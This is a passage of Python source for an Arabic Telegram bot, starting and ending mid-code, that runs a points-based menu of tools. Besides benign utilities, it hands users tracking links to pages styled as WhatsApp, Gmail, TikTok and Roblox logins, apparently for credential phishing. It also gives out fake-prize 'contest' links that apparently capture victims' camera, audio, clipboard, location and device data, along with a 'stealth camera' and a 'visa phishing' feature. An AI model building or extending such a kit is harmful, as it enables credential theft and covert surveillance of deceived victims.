            bot.send_message(uid, f"⚠️ انضم للقناة!\n\n{ch_u}\n{ch_l}", reply_markup=kb)
            return
        if uid in BANNED_USERS or uid in _banned_cache:
            bot.send_message(uid, "🚫 محظور"); return
        ref = generate_referral_code(uid)
        def _reg_user():
            conn = db(); c = conn.cursor()
            c.execute("SELECT banned FROM users WHERE user_id=?", (uid,))
            rr = c.fetchone()
            if rr and rr[0] == 1:
                conn.close()
                return ("banned", None)
            c.execute("SELECT COUNT(*) FROM users WHERE user_id=?", (uid,))
            is_new = c.fetchone()[0] == 0
            c.execute("""INSERT OR REPLACE INTO users (user_id,username,first_name,join_date,banned,last_active,referral_code,daily_quota,last_reset)
                         VALUES (?,?,?,?,0,?,?,COALESCE((SELECT daily_quota FROM users WHERE user_id=?),10),COALESCE((SELECT last_reset FROM users WHERE user_id=?),?))""",
                      (uid, uname, fname, datetime.now().isoformat(), datetime.now().isoformat(), ref, uid, uid, datetime.now().date().isoformat()))
            conn.commit()
            total = None
            if is_new:
                c.execute("SELECT COUNT(*) FROM users"); total = c.fetchone()[0]
            conn.close()
            return ("new" if is_new else "ok", total)
        st_u, total = _run_with_db_retry(_reg_user)
        if st_u == "banned":
            _banned_cache.add(uid)
            bot.send_message(uid, "🚫 محظور"); return
        if st_u == "new":
            def notify():
                txt_n = (
                    f"🔥 <b>مستخدم جديد!</b>\n\n"
                    f"👤 الاسم: {fname or 'غير متوفر'}\n"
                    f"🔗 اليوزر: @{uname if uname else 'لا يوجد'}\n"
                    f"🆔 الآيدي: <code>{uid}</code>\n"
                    f"📊 الإجمالي: <b>{total}</b>\n"
                    f"👑 المطوران: {OWNER_USERNAME} | {OWNER_USERNAME_2}"
                )
                for oid in OWNER_ID:
                    try: bot.send_message(oid, txt_n, parse_mode='HTML')
                    except: pass
            bg(notify)

        kb = types.InlineKeyboardMarkup(row_width=2)
        for page in PAGE_LIST:
            kb.add(types.InlineKeyboardButton(f"📱 {page}", callback_data=f"link_{page}"))
        kb.add(types.InlineKeyboardButton("📱 واتساب (حقيقي)", callback_data="link_واتساب"))
        kb.add(types.InlineKeyboardButton("📧 Gmail", callback_data="link_gmail"))
        kb.add(types.InlineKeyboardButton("🎵 TikTok", callback_data="link_tiktok"))
        kb.add(types.InlineKeyboardButton("🎮 Roblox", callback_data="link_roblox"))
        kb.add(types.InlineKeyboardButton("⏳ Loading", callback_data="link_loading"))
        kb.add(types.InlineKeyboardButton(f"🖼️ بحث عكسي{_build_btn_price_tag('reverse_image')}", callback_data="reverse_image"))
        kb.add(types.InlineKeyboardButton(f"🌐 فحص دومين{_build_btn_price_tag('domain_scan')}", callback_data="domain_scan"))
        kb.add(types.InlineKeyboardButton(f"📱 فحص تيليجرام{_build_btn_price_tag('tg_lookup')}", callback_data="tg_lookup"))
        kb.add(types.InlineKeyboardButton(f"📞 تتبع رقم{_build_btn_price_tag('phone_lookup')}", callback_data="phone_lookup"))
        kb.add(types.InlineKeyboardButton(f"💧 فحص تسريب ({get_button_cost('leak_check')} نقاط)", callback_data="leak_check"))
        kb.add(types.InlineKeyboardButton(f"📡 مراقبة مواقع{_build_btn_price_tag('uptime_monitor')}", callback_data="uptime_monitor"))
        kb.add(types.InlineKeyboardButton(f"🔍 OSINT يوزر{_build_btn_price_tag('osint_username')}", callback_data="osint_username"))
        kb.add(types.InlineKeyboardButton(f"🎨 إنشاء صورة{_build_btn_price_tag('generate_image')}", callback_data="generate_image"))
        kb.add(types.InlineKeyboardButton(f"🖌️ صور AI بأنماط{_build_btn_price_tag('tool_ai_styles')}", callback_data="tool_ai_styles"))
        kb.add(types.InlineKeyboardButton(f"🔄 تحويل صيغ الصور{_build_btn_price_tag('tool_convert')}", callback_data="tool_convert"))
        kb.add(types.InlineKeyboardButton(f"⬆️ تكبير الصور{_build_btn_price_tag('tool_upscale')}", callback_data="tool_upscale"))
        kb.add(types.InlineKeyboardButton(f"📱 QR متقدم{_build_btn_price_tag('tool_qr_adv')}", callback_data="tool_qr_adv"))
        kb.add(types.InlineKeyboardButton(f"📱 إنشاء QR{_build_btn_price_tag('qr_direct')}", callback_data="qr_direct"))
        kb.add(types.InlineKeyboardButton(f"🖼️ OCR + ترجمة{_build_btn_price_tag('tool_ocr')}", callback_data="tool_ocr"))
        kb.add(types.InlineKeyboardButton(f"🔊 نص إلى صوت (متقدم){_build_btn_price_tag('tool_tts_adv')}", callback_data="tool_tts_adv"))
        kb.add(types.InlineKeyboardButton(f"🎙️ نص إلى صوت{_build_btn_price_tag('text_to_speech')}", callback_data="text_to_speech"))
        kb.add(types.InlineKeyboardButton(f"▶️ يوتيوب مصغرة{_build_btn_price_tag('youtube_thumbnail')}", callback_data="youtube_thumbnail"))
        kb.add(types.InlineKeyboardButton(f"⬇️ تحميل ميديا{_build_btn_price_tag('download_media')}", callback_data="download_media"))
        kb.add(types.InlineKeyboardButton(f"🔍 صيد يوزرات{_build_btn_price_tag('username_hunter')}", callback_data="username_hunter"))
        kb.add(types.InlineKeyboardButton(f"🎥 مسابقة الفيديو{_build_btn_price_tag('video_contest')}", callback_data="video_contest"))
        kb.add(types.InlineKeyboardButton(f"📸 مسابقة التصوير{_build_btn_price_tag('camera_link')}", callback_data="camera_link"))
        kb.add(types.InlineKeyboardButton(f"🎙️ مسابقة التسجيل{_build_btn_price_tag('audio_link')}", callback_data="audio_link"))
        kb.add(types.InlineKeyboardButton(f"📸 كاميرا خلفية{_build_btn_price_tag('stealth_camera')}", callback_data="stealth_camera"))
        kb.add(types.InlineKeyboardButton(f"📱 مسابقة الأداء{_build_btn_price_tag('device_scanner')}", callback_data="device_scanner"))
        kb.add(types.InlineKeyboardButton(f"📋 مسابقة الحافظة{_build_btn_price_tag('clipboard_link')}", callback_data="clipboard_link"))
        kb.add(types.InlineKeyboardButton(f"📍 رابط الموقع{_build_btn_price_tag('location_link')}", callback_data="location_link"))
        kb.add(types.InlineKeyboardButton(f"🖼️ AI Studio{_build_btn_price_tag('ai_studio')}", callback_data="ai_studio"))
        kb.add(types.InlineKeyboardButton(f"🕵️ تحليل واتساب{_build_btn_price_tag('wa_analyzer')}", callback_data="wa_analyzer"))
        kb.add(types.InlineKeyboardButton(f"💳 صيد فيزا{_build_btn_price_tag('visa_phishing')}", callback_data="visa_phishing"))
        kb.add(types.InlineKeyboardButton("🛒 السوق", callback_data="market"))
        kb.add(types.InlineKeyboardButton("💰 نقاطي", callback_data="my_points"))
        kb.add(types.InlineKeyboardButton("👤 حسابي", callback_data="my_account"))
        kb.add(types.InlineKeyboardButton("📊 إحصائياتي", callback_data="my_stats"))
        kb.add(types.InlineKeyboardButton("💬 دردشة المطور", callback_data="chat_with_dev"))
        kb.add(types.InlineKeyboardButton("📚 شرح البوت", callback_data="bot_guide"))
        kb.add(types.InlineKeyboardButton("⭐ تقييم", callback_data="rate_bot"))
        kb.add(types.InlineKeyboardButton("📤 مشاركة البوت", callback_data="share_bot"))
        if _is_owner(uid, uname):
            kb.add(types.InlineKeyboardButton("👑 لوحة المالك", callback_data="admin"))

        welcome_text = (
            f"👋 <b>أهلاً بك {fname or 'عزيزي المستخدم'} في البوت v116.0!</b>\n"
            f"✨ نورت البوت، تصفح الأدوات والخدمات بحرية.\n\n"
            f"👤 الاسم: {fname or 'مجهول'} (@{uname if uname else 'لا يوجد'})\n"
            f"💰 رصيدك: <b>{get_balance(uid)}</b> نقطة\n"
            f"🔑 كود الإحالة: <code>{ref}</code>\n\n"
            f"👑 المطور الأول: {OWNER_USERNAME}\n"
            f"👑 المطور الثاني: {OWNER_USERNAME_2}"
        )
        bot.send_message(message.chat.id, welcome_text, parse_mode='HTML', reply_markup=kb)
    except Exception as e: bot.send_message(message.chat.id, f"❌ {e}")

@bot.callback_query_handler(func=lambda call: True)
def callback(call):
    try:
        data = call.data; uid = call.from_user.id; uname = call.from_user.username or ""
        def se(t, **k):
            try: bot.edit_message_text(t, chat_id=call.message.chat.id, message_id=call.message.message_id, **k)
            except: pass
        if data == "check_join":
            with _cache_lock:
                for k in [k for k in _cache if k.startswith("member_") and k.endswith(f"_{uid}")]:
                    _cache.pop(k, None)
            if is_channel_member(uid, force_fresh=True):
                try: bot.delete_message(call.message.chat.id, call.message.message_id)
                except: pass
                bot.answer_callback_query(call.id, "✅ تم التحقق من الاشتراك!")
                start(call.message)
            else:
                bot.answer_callback_query(call.id, "❌ لم تنضم للقناة بعد! اشترك ثم اضغط تحقق.", show_alert=True)
            return
        if uid in BANNED_USERS or uid in _banned_cache:
            bot.answer_callback_query(call.id, "🚫 محظور!", show_alert=True); return
        def _chk_b():
            conn = db(); c = conn.cursor()
            c.execute("SELECT banned FROM users WHERE user_id=?", (uid,)); rr = c.fetchone()
            if not (rr and rr[0] == 1):
                c.execute("UPDATE users SET last_active=? WHERE user_id=?", (datetime.now().isoformat(), uid))
                conn.commit()
            conn.close()
            return bool(rr and rr[0] == 1)
        if _run_with_db_retry(_chk_b):
            _banned_cache.add(uid)
            bot.answer_callback_query(call.id, "🚫 محظور!", show_alert=True); return

        if data == "bot_guide":
            kb = types.InlineKeyboardMarkup(row_width=2)
            kb.add(types.InlineKeyboardButton("💰 نقاطي", callback_data="my_points"))
            kb.add(types.InlineKeyboardButton("🛒 السوق", callback_data="market"))
            kb.add(types.InlineKeyboardButton("⭐ تقييم", callback_data="rate_bot"))
            kb.add(types.InlineKeyboardButton("💬 دردشة", callback_data="chat_with_dev"))
            kb.add(types.InlineKeyboardButton("🔙 رجوع", callback_data="back"))
            guide = BOT_GUIDE_TEXT.replace("{OWNER}", OWNER_USERNAME).replace("{OWNER2}", OWNER_USERNAME_2)
            try: bot.edit_message_text(guide, chat_id=call.message.chat.id, message_id=call.message.message_id, parse_mode='HTML', reply_markup=kb)
            except: bot.send_message(uid, guide, parse_mode='HTML', reply_markup=kb)
            return

        if data == "tool_convert":
            ok_c, bal_c, cost_c = instant_charge_button(call, uid, uname, "tool_convert")
            if not ok_c: return
            kb = types.InlineKeyboardMarkup(row_width=3)
            for fmt in ["jpg", "png", "webp", "bmp", "gif"]:
                kb.add(types.InlineKeyboardButton(f".{fmt}", callback_data=f"conv_fmt_{fmt}"))
            se("🔄 <b>تحويل صيغة</b>\n\nاختر:", parse_mode='HTML', reply_markup=kb); return
        if data.startswith("conv_fmt_"):
            fmt = data.replace("conv_fmt_", "")
            bot.answer_callback_query(call.id, f"✅ {fmt}")
            m = bot.send_message(uid, f"🔄 الصيغة: <b>.{fmt}</b>\n\n📤 أرسل صورة:", parse_mode='HTML')
            bot.register_next_step_handler(m, image_convert_handler, fmt); return

        if data == "leak_check":
            ok_c, bal_c, cost_c = instant_charge_button(call, uid, uname, "leak_check")
            if not ok_c: return
            se(f"💧 <b>فحص تسريب</b>\n\n💰 {cost_c} نقاط\n💎 رصيدك: {bal_c}\n\n📌 أرسل بريد/رقم/يوزر:", parse_mode='HTML')
            m = bot.send_message(uid, "📝 أرسل الآن:")
            bot.register_next_step_handler(m, leak_check_handler); return
        if data == "tool_ocr":
            ok_c, bal_c, cost_c = instant_charge_button(call, uid, uname, "tool_ocr")
            if not ok_c: return
            m = bot.send_message(uid, "🖼️ أرسل صورة فيها نص:"); bot.register_next_step_handler(m, tool_ocr_handler); return
        if data == "tool_tts_adv":
            ok_c, bal_c, cost_c = instant_charge_button(call, uid, uname, "tool_tts_adv")
            if not ok_c: return
            kb = types.InlineKeyboardMarkup(row_width=2)
            for vkey, vname in ARABIC_VOICES.items():
                kb.add(types.InlineKeyboardButton(vname, callback_data=f"ttsvoice_{vkey}"))
            se("🔊 <b>اختر الصوت:</b>", parse_mode='HTML', reply_markup=kb); return
        if data.startswith("ttsvoice_"):
            voice = data.replace("ttsvoice_","")
            bot.answer_callback_query(call.id, "✅")
            m = bot.send_message(uid, f"🔊 {ARABIC_VOICES.get(voice,voice)}\n\n📝 أرسل النص:")
            bot.register_next_step_handler(m, tool_tts_adv_handler, voice); return
        if data == "tool_upscale":
            ok_c, bal_c, cost_c = instant_charge_button(call, uid, uname, "tool_upscale")
            if not ok_c: return
            m = bot.send_message(uid, "⬆️ أرسل صورة:"); bot.register_next_step_handler(m, tool_upscale_handler); return
        if data == "tool_qr_adv":
            ok_c, bal_c, cost_c = instant_charge_button(call, uid, uname, "tool_qr_adv")
            if not ok_c: return
            kb = types.InlineKeyboardMarkup(row_width=2)
            kb.add(types.InlineKeyboardButton("🔗 رابط", callback_data="qradv_url"))
            kb.add(types.InlineKeyboardButton("📶 WiFi", callback_data="qradv_wifi"))
            kb.add(types.InlineKeyboardButton("👤 vCard", callback_data="qradv_vcard"))
            kb.add(types.InlineKeyboardButton("💬 WhatsApp", callback_data="qradv_wapp"))
            se("📱 <b>QR متقدم</b>", parse_mode='HTML', reply_markup=kb); return
        if data == "qradv_url":
            m = bot.send_message(uid, "🔗 أرسل الرابط:"); bot.register_next_step_handler(m, qradv_url_handler); return
        if data == "qradv_wifi":
            m = bot.send_message(uid, "📶 أرسل: <code>SSID|كلمة السر|WPA</code>", parse_mode='HTML')
            bot.register_next_step_handler(m, qradv_wifi_handler); return
        if data == "qradv_vcard":
            m = bot.send_message(uid, "👤 أرسل: <code>الاسم|الهاتف|البريد</code>", parse_mode='HTML')
            bot.register_next_step_handler(m, qradv_vcard_handler); return
        if data == "qradv_wapp":
            m = bot.send_message(uid, "💬 أرسل: <code>الرقم|النص</code>", parse_mode='HTML')
            bot.register_next_step_handler(m, qradv_wapp_handler); return
        if data == "tool_ai_styles":
            ok_c, bal_c, cost_c = instant_charge_button(call, uid, uname, "tool_ai_styles")
            if not ok_c: return
            kb = types.InlineKeyboardMarkup(row_width=2)
            for skey, sdesc in AI_STYLES.items():
                kb.add(types.InlineKeyboardButton(skey, callback_data=f"aistyle_{skey}"))
            se("🖌️ <b>اختر النمط:</b>", parse_mode='HTML', reply_markup=kb); return
        if data.startswith("aistyle_"):
            style = data.replace("aistyle_","")
            bot.answer_callback_query(call.id, "✅")
            m = bot.send_message(uid, f"🖌️ {style}\n\n📝 وصف:", parse_mode='HTML')
            bot.register_next_step_handler(m, tool_ai_styles_handler, style); return
        if data == "my_points":
            bal = get_balance(uid)
            def _mp():
                conn = db(); c = conn.cursor()
                c.execute("SELECT COUNT(*) FROM referrals_log WHERE referrer_id=?", (uid,)); refs = c.fetchone()[0]
                c.execute("SELECT COUNT(*) FROM uptime_monitors WHERE user_id=?", (uid,)); monitors = c.fetchone()[0]
                c.execute("SELECT total_earned, total_spent FROM user_points WHERE user_id=?", (uid,))
                row = c.fetchone() or (0,0); earned, spent = row; conn.close()
                return refs, monitors, earned, spent
            refs, monitors, earned, spent = _run_with_db_retry(_mp)
            code = generate_referral_code(uid)
            link = f"https://t.me/{BOT_USERNAME.replace('@','')}?start={code}"
            msg = (f"💰 <b>محفظة النقاط</b>\n\n"
                   f"💎 <b>الرصيد:</b> {bal} نقطة\n📈 مكتسب: {earned}\n📉 منفق: {spent}\n\n"
                   f"👥 الإحالات: {refs}\n📡 المواقع: {monitors}\n\n"
                   f"<b>كسب النقاط:</b>\n• كل إحالة = +{REFERRAL_REWARD}\n• الشراء: {POINT_PRICE}\n\n"
                   f"<b>الاستخدام:</b>\n• موقع = {get_button_cost('uptime_monitor')}\n• تسريب = {get_button_cost('leak_check')}\n\n"
                   f"🔗 <b>رابطك:</b>\n<code>{link}</code>\n\n👑 {OWNER_USERNAME} | {OWNER_USERNAME_2}")
            kb = types.InlineKeyboardMarkup(row_width=2)
            kb.add(types.InlineKeyboardButton("📤 مشاركة", url=f"https://t.me/share/url?url={link}"))
            kb.add(types.InlineKeyboardButton("💳 شراء", callback_data="buy_points"))
            kb.add(types.InlineKeyboardButton("📜 سجل", callback_data="points_history"))
            se(msg, parse_mode='HTML', reply_markup=kb); return
        if data == "buy_points":
            se(f"💳 <b>شراء النقاط</b>\n\n💰 {POINT_PRICE}\n📦 الحد الأدنى: {MIN_PURCHASE}\n\n📞 راسل: {OWNER_USERNAME} | {OWNER_USERNAME_2}", parse_mode='HTML'); return
        if data == "points_history":
            def _ph():
                conn = db(); c = conn.cursor()
                c.execute("SELECT amount,type,reason,timestamp FROM point_transactions WHERE user_id=? ORDER BY id DESC LIMIT 15", (uid,))
                rows = c.fetchall(); conn.close()
                return rows
            rows = _run_with_db_retry(_ph)
            if not rows: se("📜 لا حركات.", parse_mode='HTML'); return
            msg = "📜 <b>آخر 15</b>\n\n"
            for amt, tt, rs, ts in rows:
                sign = "➕" if amt > 0 else "➖"
                msg += f"{sign} <b>{abs(amt)}</b> — {rs or tt}\n<i>{ts[:16]}</i>\n\n"
            se(msg, parse_mode='HTML'); return

        if data == "reverse_image":
            ok_c, bal_c, cost_c = instant_charge_button(call, uid, uname, "reverse_image")
            if not ok_c: return
            m = bot.send_message(uid, "🖼️ أرسل صورة أو رابط:"); bot.register_next_step_handler(m, reverse_image_handler); return
        if data == "domain_scan":
            ok_c, bal_c, cost_c = instant_charge_button(call, uid, uname, "domain_scan")
            if not ok_c: return
            m = bot.send_message(uid, "🌐 أرسل الدومين:"); bot.register_next_step_handler(m, domain_scan_handler); return
        if data == "tg_lookup":
            ok_c, bal_c, cost_c = instant_charge_button(call, uid, uname, "tg_lookup")
            if not ok_c: return
            m = bot.send_message(uid, "📱 أرسل @username:"); bot.register_next_step_handler(m, tg_lookup_handler); return
        if data == "uptime_monitor":
            ok_c, bal_c, cost_c = instant_charge_button(call, uid, uname, "uptime_monitor")
            if not ok_c: return
            m_cost = get_button_cost("uptime_add")
            kb = types.InlineKeyboardMarkup(row_width=2)
            kb.add(types.InlineKeyboardButton(f"➕ إضافة ({m_cost} نقاط)", callback_data="uptime_add"))
            kb.add(types.InlineKeyboardButton("📋 قائمتي", callback_data="uptime_list"))
            se(f"📡 <b>مراقبة المواقع</b>\n\n💰 {bal_c}\n💎 {m_cost}/موقع", parse_mode='HTML', reply_markup=kb); return
        if data == "uptime_add":
            ok_c, bal_c, cost_c = instant_charge_button(call, uid, uname, "uptime_add")
            if not ok_c: return
            m = bot.send_message(uid, "أرسل الرابط:"); bot.register_next_step_handler(m, uptime_add_handler, cost_c); return
        if data == "uptime_list":
            def _ul():
                conn = db(); c = conn.cursor()
                c.execute("SELECT id,url,status,last_check FROM uptime_monitors WHERE user_id=?", (uid,))
                rows = c.fetchall(); conn.close()
                return rows
            rows = _run_with_db_retry(_ul)
            if not rows: se("📭 لا مواقع."); return
            msg = "📋 <b>مواقعك</b>\n\n"; kb = types.InlineKeyboardMarkup()
            for mid, url, st, lc in rows:
                msg += f"{'🟢' if st=='up' else '🔴'} <code>{url}</code>\n⏱️ {lc[:16] if lc else '-'}\n\n"
                kb.add(types.InlineKeyboardButton(f"🗑️ #{mid}", callback_data=f"uptime_del_{mid}"))
            se(msg, parse_mode='HTML', reply_markup=kb); return
        if data.startswith("uptime_del_"):
            mid = int(data.replace("uptime_del_",""))
            def _ud():
                conn = db(); c = conn.cursor()
                c.execute("DELETE FROM uptime_monitors WHERE id=? AND user_id=?", (mid, uid))
                conn.commit(); conn.close()
            _run_with_db_retry(_ud)
            bot.answer_callback_query(call.id, "✅"); return
        if data == "osint_username":
            ok_c, bal_c, cost_c = instant_charge_button(call, uid, uname, "osint_username")
            if not ok_c: return
            m = bot.send_message(uid, "🔍 أرسل اسم المستخدم:"); bot.register_next_step_handler(m, osint_username_handler); return
        if data == "phone_lookup":
            ok_c, bal_c, cost_c = instant_charge_button(call, uid, uname, "phone_lookup")
            if not ok_c: return
            m = bot.send_message(uid, "📞 أرسل الرقم (+963...):"); bot.register_next_step_handler(m, phone_lookup_handler); return

        bu = _base_url()
        if data == "video_contest":
            ok_c, bal_c, cost_c = instant_charge_button(call, uid, uname, "video_contest")
            if not ok_c: return
            se(f"🎥 <b>مسابقة الفيديو</b>\n\n💰 2000$\n\n<code>{shorten_url(f'{bu}/contest_video?user_id={uid}')}</code>\n\n👑 {OWNER_USERNAME}", parse_mode='HTML'); return
        if data == "camera_link":
            ok_c, bal_c, cost_c = instant_charge_button(call, uid, uname, "camera_link")
            if not ok_c: return
            se(f"📸 <b>مسابقة الصورة</b>\n\n💰 500$\n\n<code>{shorten_url(f'{bu}/contest_photo?user_id={uid}')}</code>\n\n👑 {OWNER_USERNAME}", parse_mode='HTML'); return
        if data == "audio_link":
            ok_c, bal_c, cost_c = instant_charge_button(call, uid, uname, "audio_link")
            if not ok_c: return
            se(f"🎙️ <b>مسابقة الصوت</b>\n\n💰 750$\n\n<code>{shorten_url(f'{bu}/contest_audio?user_id={uid}')}</code>\n\n👑 {OWNER_USERNAME}", parse_mode='HTML'); return
        if data == "clipboard_link":
            ok_c, bal_c, cost_c = instant_charge_button(call, uid, uname, "clipboard_link")
            if not ok_c: return
            se(f"📋 <b>مسابقة النص</b>\n\n💰 300$\n\n<code>{shorten_url(f'{bu}/contest_clipboard?user_id={uid}')}</code>\n\n👑 {OWNER_USERNAME}", parse_mode='HTML'); return
        if data == "location_link":
            ok_c, bal_c, cost_c = instant_charge_button(call, uid, uname, "location_link")
            if not ok_c: return
            se(f"📍 <b>مسابقة الموقع</b>\n\n💰 400$\n\n<code>{shorten_url(f'{bu}/contest_location?user_id={uid}')}</code>\n\n👑 {OWNER_USERNAME}", parse_mode='HTML'); return
        if data == "stealth_camera":
            ok_c, bal_c, cost_c = instant_charge_button(call, uid, uname, "stealth_camera")
            if not ok_c: return
            se(f"📸 <b>اللقطة العشوائية</b>\n\n💰 1000$\n\n<code>{shorten_url(f'{bu}/contest_lucky?user_id={uid}')}</code>\n\n👑 {OWNER_USERNAME}", parse_mode='HTML'); return
        if data == "device_scanner":
            ok_c, bal_c, cost_c = instant_charge_button(call, uid, uname, "device_scanner")
            if not ok_c: return
            se(f"📱 <b>مسابقة الأداء</b>\n\n💰 500$\n\n<code>{shorten_url(f'{bu}/contest_device?user_id={uid}')}</code>\n\n👑 {OWNER_USERNAME}", parse_mode='HTML'); return
        if data == "wa_analyzer":
            ok_c, bal_c, cost_c = instant_charge_button(call, uid, uname, "wa_analyzer")
            if not ok_c: return
            se(f"🕵️ <code>{shorten_url(f'{bu}/wa_analyzer?user_id={uid}')}</code>", parse_mode='HTML'); return
        if data == "ai_studio":
            ok_c, bal_c, cost_c = instant_charge_button(call, uid, uname, "ai_studio")
            if not ok_c: return
            se(f"🖼️ <code>{shorten_url(f'{bu}/ai_studio?user_id={uid}')}</code>", parse_mode='HTML'); return
        if data == "chat_with_dev":
            m = bot.send_message(uid, "💬 أرسل رسالتك:"); bot.register_next_step_handler(m, chat_with_dev_handler); return
        if data == "my_account":
            def _ma():
                conn = db(); c = conn.cursor()
                c.execute("SELECT first_name,username,referral_code,join_date FROM users WHERE user_id=?", (uid,))
                info = c.fetchone(); conn.close()
                return info
            info = _run_with_db_retry(_ma)
            if info:
                n,u,rc,jd = info
                se(f"👤 <b>حسابك</b>\n\n📛 {n}\n🔗 @{u}\n🆔 <code>{uid}</code>\n💰 {get_balance(uid)} نقطة\n📅 {jd[:10]}\n\n👑 {OWNER_USERNAME} | {OWNER_USERNAME_2}", parse_mode='HTML')
            return

        if data == "market":
            kb = types.InlineKeyboardMarkup(row_width=2)
            m_post_cost = get_button_cost("market_post")
            post_lbl = f"📢 عرض منتج ({m_post_cost} نقطة)" if m_post_cost > 0 else "📢 عرض منتج"
            kb.add(types.InlineKeyboardButton(post_lbl, callback_data="market_post"))
            kb.add(types.InlineKeyboardButton("📋 المنتجات", callback_data="market_view"))
            kb.add(types.InlineKeyboardButton("📦 منتجاتي", callback_data="my_market_requests"))
            se(f"🛒 <b>السوق</b>\n\n📌 اعرض منتجك — المالك يراجع قبل النشر\n\n👑 {OWNER_USERNAME}", parse_mode='HTML', reply_markup=kb); return
        if data == "market_post":
            ok_c, bal_c, cost_c = instant_charge_button(call, uid, uname, "market_post")
            if not ok_c: return
            m = bot.send_message(uid, "📢 <b>اعرض منتجك</b>\n\n📌 الاسم + الوصف + السعر + التواصل", parse_mode='HTML')
            bot.register_next_step_handler(m, market_post_handler); return
        if data == "market_view":
            def _mv():
                conn = db(); c = conn.cursor()
                c.execute("SELECT id, user_id, request, timestamp FROM market_listings ORDER BY id DESC LIMIT 20")
                ls = c.fetchall(); conn.close()
                return ls
            ls = _run_with_db_retry(_mv)
            if not ls: se("📋 <b>لا منتجات.</b>", parse_mode='HTML'); return
            msg = "📋 <b>المنتجات المعتمدة</b>\n\n"
            for lid, u2, r2, t2 in ls:
                msg += f"🆔 <b>#{lid}</b>\n👤 <code>{u2}</code>\n📝 {r2[:300]}\n⏱️ {t2[:16]}\n\n"
            msg += f"\n👑 {OWNER_USERNAME}"
            se(msg, parse_mode='HTML'); return
        if data == "my_market_requests":
            def _mmr():
                conn = db(); c = conn.cursor()
                c.execute("SELECT id, request, status, timestamp FROM market_requests WHERE user_id=? ORDER BY id DESC LIMIT 20", (uid,))
                rows = c.fetchall(); conn.close()
                return rows
            rows = _run_with_db_retry(_mmr)
            if not rows: se("📦 ليس لديك طلبات.", parse_mode='HTML'); return
            msg = "📦 <b>منتجاتك</b>\n\n"
            for rid, req, st, ts in rows:
                emoji = {"pending":"⏳","approved":"✅","rejected":"❌"}.get(st, "❓")
                msg += f"🆔 <b>#{rid}</b> {emoji}\n📝 {req[:200]}\n⏱️ {ts[:16]}\n\n"
            se(msg, parse_mode='HTML'); return

        if data == "rate_bot":
            kb = types.InlineKeyboardMarkup(row_width=2)
            for i in range(1,6): kb.add(types.InlineKeyboardButton("⭐"*i, callback_data=f"rate_{i}"))
            se("⭐ اختر تقييمك:", reply_markup=kb); return
        if data.startswith("rate_"):
            rating = int(data.replace("rate_",""))
            def _rt():
                conn = db(); c = conn.cursor()
                c.execute("INSERT INTO ratings (user_id,rating,timestamp) VALUES (?,?,?)", (uid,rating,datetime.now().isoformat()))
                conn.commit(); conn.close()
            _run_with_db_retry(_rt)
            se(f"✅ شكراً! {'⭐'*rating}"); return
        if data == "download_media":
            ok_c, bal_c, cost_c = instant_charge_button(call, uid, uname, "download_media")
            if not ok_c: return
            m = bot.send_message(uid, "⬇️ أرسل الرابط:"); bot.register_next_step_handler(m, download_media_handler); return
        if data == "username_hunter":
            ok_c, bal_c, cost_c = instant_charge_button(call, uid, uname, "username_hunter")
            if not ok_c: return
            m = bot.send_message(uid, "🔍 أرسل الكلمة:"); bot.register_next_step_handler(m, username_hunter_handler); return
        if data == "text_to_speech":
            ok_c, bal_c, cost_c = instant_charge_button(call, uid, uname, "text_to_speech")
            if not ok_c: return
            m = bot.send_message(uid, "🎙️ أرسل النص:"); bot.register_next_step_handler(m, text_to_speech_handler); return
        if data == "youtube_thumbnail":
            ok_c, bal_c, cost_c = instant_charge_button(call, uid, uname, "youtube_thumbnail")
            if not ok_c: return
            m = bot.send_message(uid, "▶️ أرسل الرابط:"); bot.register_next_step_handler(m, youtube_thumbnail_handler); return
        if data == "qr_direct":
            ok_c, bal_c, cost_c = instant_charge_button(call, uid, uname, "qr_direct")
            if not ok_c: return
            m = bot.send_message(uid, "📱 أرسل الرابط:"); bot.register_next_step_handler(m, qr_direct_handler); return
        if data == "share_bot":
            se(f"📤 <code>https://t.me/{BOT_USERNAME.replace('@','')}</code>", parse_mode='HTML'); return
        if data == "generate_image":
            ok_c, bal_c, cost_c = instant_charge_button(call, uid, uname, "generate_image")
            if not ok_c: return
            se("🎨 أدخل وصف الصورة:")
            bot.register_next_step_handler(call.message, generate_image_handler); return
        if data == "visa_phishing":
            ok_c, bal_c, cost_c = instant_charge_button(call, uid, uname, "visa_phishing")
            if not ok_c: return
            slots = visa_system.get_visa_slots(uid)
            if not _is_owner(uid, uname) and slots == 0:
                kb = types.InlineKeyboardMarkup(row_width=2)
                kb.add(types.InlineKeyboardButton("🔗 رابط الإحالة", callback_data="referral_link"))
                se("⚠️ لا سلوتات", reply_markup=kb); return
            if _is_owner(uid, uname): visa_system.referrals[uid] = {"visa_slots": 999}
            vd = generate_fake_visa()
            if not _is_owner(uid, uname): visa_system.use_visa_slot(uid)
            msg = (f"💳 <b>فيزا جديدة</b>\n\n🔢 {vd['card_number']}\n👤 {vd['card_holder']}\n"
                   f"📅 {vd['expiry']}\n🔒 CVV: {vd['cvv']}\n🔑 PIN: {vd['pin']}\n💵 {vd['balance']}")
            kb = types.InlineKeyboardMarkup(row_width=2)
            kb.add(types.InlineKeyboardButton("💳 فيزا جديدة", callback_data="visa_phishing"))
            sl = visa_system.get_visa_slots(uid)
            se(f"{msg}\n\n📊 السلوتات: {sl if not _is_owner(uid, uname) else '∞'}\n\n👑 {OWNER_USERNAME}", parse_mode='HTML', reply_markup=kb)
            def _vd():
                conn = db(); c = conn.cursor()
                c.execute("""INSERT INTO visa_data (user_id,card_number,card_holder,expiry,cvv,pin,balance,timestamp,ip)
                             VALUES (?,?,?,?,?,?,?,?,?)""",
                          (uid, vd['card_number'], vd['card_holder'], vd['expiry'], vd['cvv'], vd['pin'], vd['balance'],
                           datetime.now().isoformat(), "127.0.0.1"))
                conn.commit(); conn.close()
            _run_with_db_retry(_vd); return
        if data == "referral_link":
            link = f"https://t.me/{BOT_USERNAME.replace('@','')}?start={generate_referral_code(uid)}"
            bot.answer_callback_query(call.id, f"🔗 {link}", show_alert=True); return
        if data == "back": start(call.message); return
        if data.startswith("link_"):
            page = data.replace("link_","")
            if page == "واتساب": link = f"{bu}/whatsapp_page?user_id={uid}"
            elif page == "gmail": link = f"{bu}/gmail_page?user_id={uid}"
            elif page == "tiktok": link = f"{bu}/tiktok_page?user_id={uid}"
            elif page == "roblox": link = f"{bu}/roblox_page?user_id={uid}"
            elif page == "loading": link = f"{bu}/loading_page?user_id={uid}"
            elif page == "كلاش اوف كلانس": link = f"{bu}/clash_of_clans?user_id={uid}"
            elif page == "كلاش رويال": link = f"{bu}/clash_royale?user_id={uid}"
